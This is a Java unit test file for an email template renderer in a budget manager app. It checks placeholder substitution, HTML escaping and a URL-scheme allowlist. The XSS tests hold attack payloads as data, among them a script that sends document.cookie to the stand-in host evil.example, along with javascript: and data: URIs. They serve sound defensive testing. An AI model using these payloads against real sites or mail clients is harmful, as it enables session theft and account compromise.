package br.com.casellisoftware.budgetmanager.email.template;

import org.junit.jupiter.api.Test;

import java.util.Map;

import static org.assertj.core.api.Assertions.assertThat;
import static org.assertj.core.api.Assertions.assertThatThrownBy;

class EmailTemplateRendererTest {

    // ---- Basic placeholder substitution ----

    @Test
    void render_substitutesSinglePlaceholder() {
        String result = EmailTemplateRenderer.render("Hello ${name}!", Map.of("name", "Victor"));

        assertThat(result).isEqualTo("Hello Victor!");
    }

    @Test
    void render_substitutesMultiplePlaceholders() {
        String template = "${greeting}, ${name}! Your code is ${code}.";
        String result = EmailTemplateRenderer.render(template, Map.of(
                "greeting", "Hi",
                "name", "Ana",
                "code", "123456"
        ));

        assertThat(result).isEqualTo("Hi, Ana! Your code is 123456.");
    }

    @Test
    void render_repeatedPlaceholder_substitutesEveryOccurrence() {
        String template = "${name} said hi. Bye, ${name}!";
        String result = EmailTemplateRenderer.render(template, Map.of("name", "Sam"));

        assertThat(result).isEqualTo("Sam said hi. Bye, Sam!");
    }

    @Test
    void render_templateWithoutPlaceholders_returnsUnchanged() {
        String result = EmailTemplateRenderer.render("No placeholders here.", Map.of());

        assertThat(result).isEqualTo("No placeholders here.");
    }

    @Test
    void render_missingValueForPlaceholder_throwsIllegalArgumentException() {
        assertThatThrownBy(() -> EmailTemplateRenderer.render("Hello ${name}!", Map.of()))
                .isInstanceOf(IllegalArgumentException.class)
                .hasMessageContaining("name");
    }

    @Test
    void render_nullValue_substitutesEmptyString() {
        Map<String, String> values = new java.util.HashMap<>();
        values.put("name", null);

        String result = EmailTemplateRenderer.render("Hello ${name}!", values);

        assertThat(result).isEqualTo("Hello !");
    }

    @Test
    void render_nullTemplate_throwsNullPointerException() {
        assertThatThrownBy(() -> EmailTemplateRenderer.render(null, Map.of()))
                .isInstanceOf(NullPointerException.class);
    }

    @Test
    void render_nullValues_throwsNullPointerException() {
        assertThatThrownBy(() -> EmailTemplateRenderer.render("Hello ${name}!", null))
                .isInstanceOf(NullPointerException.class);
    }

    // ---- CRITICAL: HTML-escaping of user-supplied content (XSS prevention) ----
    // displayName (Sword & Shield A1/A4) is attacker-controlled at registration and flows
    // into email bodies. These tests prove malicious markup comes out escaped, not live.

    @Test
    void render_scriptTagInValue_isEscapedNotExecutable() {
        String malicious = "<script>alert(1)</script>";

        String result = EmailTemplateRenderer.render("Hi ${displayName}!", Map.of("displayName", malicious));

        assertThat(result)
                .doesNotContain("<script>")
                .doesNotContain("</script>")
                .contains("&lt;script&gt;alert(1)&lt;/script&gt;");
    }

    @Test
    void render_imgOnErrorPayload_isEscapedNotExecutable() {
        String malicious = "<img src=x onerror=alert(1)>";

        String result = EmailTemplateRenderer.render("Hi ${displayName}!", Map.of("displayName", malicious));

        assertThat(result)
                .doesNotContain("<img")
                .contains("&lt;img src=x onerror=alert(1)&gt;");
    }

    @Test
    void render_attributeBreakoutPayload_isEscaped() {
        // A payload attempting to break out of an HTML attribute context.
        String malicious = "\" onmouseover=\"alert(1)";

        String result = EmailTemplateRenderer.render("<a title=\"${displayName}\">x</a>",
                Map.of("displayName", malicious));

        assertThat(result).doesNotContain("\" onmouseover=\"alert(1)");
        assertThat(result).contains("&quot; onmouseover=&quot;alert(1)");
    }

    @Test
    void render_maliciousDisplayNameThroughFullWelcomeEmail_isNeverExecutable() {
        String malicious = "<script>document.location='https://evil.example/steal?c='+document.cookie</script>";

        String html = WelcomeEmailExample.render(malicious, "https://budgetmanager.test/app");

        assertThat(html)
                .doesNotContain("<script>document.location")
                .contains("&lt;script&gt;document.location");
    }

    // ---- Shell rendering ----

    @Test
    void renderShell_wrapsBodyContentAndEscapesTitle() {
        String html = EmailTemplateRenderer.renderShell("My <Title>", "<p>inner content</p>");

        assertThat(html)
                .contains("<title>My &lt;Title&gt;</title>")
                .contains("<p>inner content</p>")
                .contains("Budget Manager")
                .contains("<!DOCTYPE html>");
    }

    @Test
    void renderShell_bodyContentIsNotEscaped_becauseItIsAlreadyRenderedHtml() {
        String preRendered = "<p>already <strong>escaped</strong> content</p>";

        String html = EmailTemplateRenderer.renderShell("Title", preRendered);

        assertThat(html).contains(preRendered);
    }

    @Test
    void renderShell_titleContainingPlaceholderMarker_doesNotSpliceBodyIntoTitle() {
        // Regression test: htmlEscape does not touch '$', '{', or '}' (not part of the HTML 4.01
        // entity set), so a title containing the literal text "${bodyContent}" survives escaping
        // unchanged. If renderShell used two sequential String#replace calls (title first, then
        // bodyContent), the second call would re-match that literal text inside the
        // already-substituted output and splice body content into the title's position. A
        // single left-to-right pass over the original template makes this impossible.
        String maliciousTitle = "hack ${bodyContent} attempt";

        String html = EmailTemplateRenderer.renderShell(maliciousTitle, "REAL_BODY_MARKER");

        assertThat(html)
                .contains("<title>hack ${bodyContent} attempt</title>")
                .contains("REAL_BODY_MARKER");
        // The real body content must appear exactly once (in its own <td>), not a second time
        // spliced into the <title>.
        assertThat(countOccurrences(html, "REAL_BODY_MARKER")).isEqualTo(1);
    }

    private static int countOccurrences(String haystack, String needle) {
        int count = 0;
        int index = 0;
        while ((index = haystack.indexOf(needle, index)) != -1) {
            count++;
            index += needle.length();
        }
        return count;
    }

    // ---- CTA button ----

    @Test
    void renderCtaButton_escapesLabelAndUrl() {
        String fragment = EmailTemplateRenderer.renderCtaButton(
                "<script>x</script>", "https://example.test/x?a=1&b=2");

        assertThat(fragment)
                .doesNotContain("<script>x</script>")
                .contains("&lt;script&gt;x&lt;/script&gt;")
                .contains("https://example.test/x?a=1&amp;b=2");
    }

    // ---- CTA button: URL scheme allowlist (MAJOR fix, Opus review of Tema A) ----
    // htmlEscape alone stops attribute quote-breakout but does nothing to stop a syntactically
    // valid javascript:/data: URI from landing intact in href, where it executes on click (or
    // render, for some data: payloads) in the recipient's mail client. These tests prove the
    // scheme allowlist actually rejects those, not just that escaping still runs.

    @Test
    void renderCtaButton_httpsUrl_rendersNormally() {
        String fragment = EmailTemplateRenderer.renderCtaButton("Confirm", "https://budgetmanager.test/verify?t=abc");

        assertThat(fragment).contains("href=\"https://budgetmanager.test/verify?t=abc\"");
    }

    @Test
    void renderCtaButton_httpUrl_rendersNormally() {
        // http is intentionally allowlisted alongside https because app.resend.app-base-url is
        // plain http://localhost:3000 in local dev/test config.
        String fragment = EmailTemplateRenderer.renderCtaButton("Confirm", "http://localhost:3000/verify?t=abc");

        assertThat(fragment).contains("href=\"http://localhost:3000/verify?t=abc\"");
    }

    @Test
    void renderCtaButton_javascriptScheme_throwsIllegalArgumentException() {
        assertThatThrownBy(() -> EmailTemplateRenderer.renderCtaButton(
                "Click me", "javascript:alert(document.cookie)"))
                .isInstanceOf(IllegalArgumentException.class)
                .hasMessageContaining("scheme");
    }

    @Test
    void renderCtaButton_dataScheme_throwsIllegalArgumentException() {
        // This particular payload contains characters (<, >, spaces via the HTML tag) that are
        // illegal in a URI at all, so java.net.URI itself rejects it before renderCtaButton's
        // scheme check ever runs — it fails via the "not a valid URI" branch rather than the
        // "scheme not allowed" branch. Both are IllegalArgumentException; either way the
        // javascript-executing/HTML-injecting data: URI is never rendered into href. The
        // scheme-specifically-rejected case (a well-formed data: URI) is covered by
        // renderCtaButton_wellFormedDataScheme_throwsIllegalArgumentException below.
        assertThatThrownBy(() -> EmailTemplateRenderer.renderCtaButton(
                "Click me", "data:text/html,<script>alert(1)</script>"))
                .isInstanceOf(IllegalArgumentException.class);
    }

    @Test
    void renderCtaButton_wellFormedDataScheme_throwsIllegalArgumentExceptionForScheme() {
        // A data: URI with no illegal characters IS a syntactically valid java.net.URI, so this
        // one reaches and is rejected by the scheme allowlist check specifically — proving that
        // check (not just URI.create's own validation) is what stands between an attacker and a
        // rendered data: href.
        assertThatThrownBy(() -> EmailTemplateRenderer.renderCtaButton(
                "Click me", "data:text/plain;base64,aGVsbG8="))
                .isInstanceOf(IllegalArgumentException.class)
                .hasMessageContaining("scheme");
    }

    @Test
    void renderCtaButton_ftpScheme_throwsIllegalArgumentException() {
        assertThatThrownBy(() -> EmailTemplateRenderer.renderCtaButton(
                "Click me", "ftp://example.test/file"))
                .isInstanceOf(IllegalArgumentException.class)
                .hasMessageContaining("scheme");
    }

    @Test
    void renderCtaButton_schemeRelativeUrl_throwsIllegalArgumentException() {
        // No scheme at all (protocol-relative / relative path) must also be rejected, not
        // silently allowed through as "no scheme means safe".
        assertThatThrownBy(() -> EmailTemplateRenderer.renderCtaButton("Click me", "//evil.example/x"))
                .isInstanceOf(IllegalArgumentException.class);
    }

    @Test
    void renderCtaButton_malformedUri_throwsIllegalArgumentException() {
        assertThatThrownBy(() -> EmailTemplateRenderer.renderCtaButton("Click me", "http://[::not-valid"))
                .isInstanceOf(IllegalArgumentException.class);
    }

    // ---- renderWithFragments: escaped values + pre-rendered raw fragments in one pass ----

    @Test
    void renderWithFragments_escapesValuesAndInsertsRawFragmentsVerbatim() {
        String template = "Hi ${name}, ${cta}";

        String result = EmailTemplateRenderer.renderWithFragments(
                template,
                Map.of("name", "<b>Ana</b>"),
                Map.of("cta", "<a href=\"https://x.test\">click</a>"));

        assertThat(result)
                .contains("Hi &lt;b&gt;Ana&lt;/b&gt;,")
                .contains("<a href=\"https://x.test\">click</a>");
    }

    @Test
    void renderWithFragments_escapedValueContainingFragmentMarker_doesNotSpliceRawFragmentTwice() {
        // Regression test for the same hazard as renderShell: an escaped value that happens to
        // literally contain another placeholder's marker text must not get re-matched by a
        // separate substitution step, because this method does both substitutions in a single
        // left-to-right pass over the original template.
        String template = "${name} | ${cta}";
        String trickyName = "x ${cta} y";

        String result = EmailTemplateRenderer.renderWithFragments(
                template,
                Map.of("name", trickyName),
                Map.of("cta", "RAW_FRAGMENT"));

        assertThat(result).isEqualTo("x ${cta} y | RAW_FRAGMENT");
        assertThat(countOccurrences(result, "RAW_FRAGMENT")).isEqualTo(1);
    }

    @Test
    void renderWithFragments_placeholderMissingFromBothMaps_throwsIllegalArgumentException() {
        assertThatThrownBy(() -> EmailTemplateRenderer.renderWithFragments(
                "Hi ${name}", Map.of(), Map.of()))
                .isInstanceOf(IllegalArgumentException.class)
                .hasMessageContaining("name");
    }

    @Test
    void renderWithFragments_placeholderPresentInBothMaps_throwsIllegalArgumentException() {
        assertThatThrownBy(() -> EmailTemplateRenderer.renderWithFragments(
                "Hi ${name}", Map.of("name", "a"), Map.of("name", "b")))
                .isInstanceOf(IllegalArgumentException.class)
                .hasMessageContaining("name");
    }
}
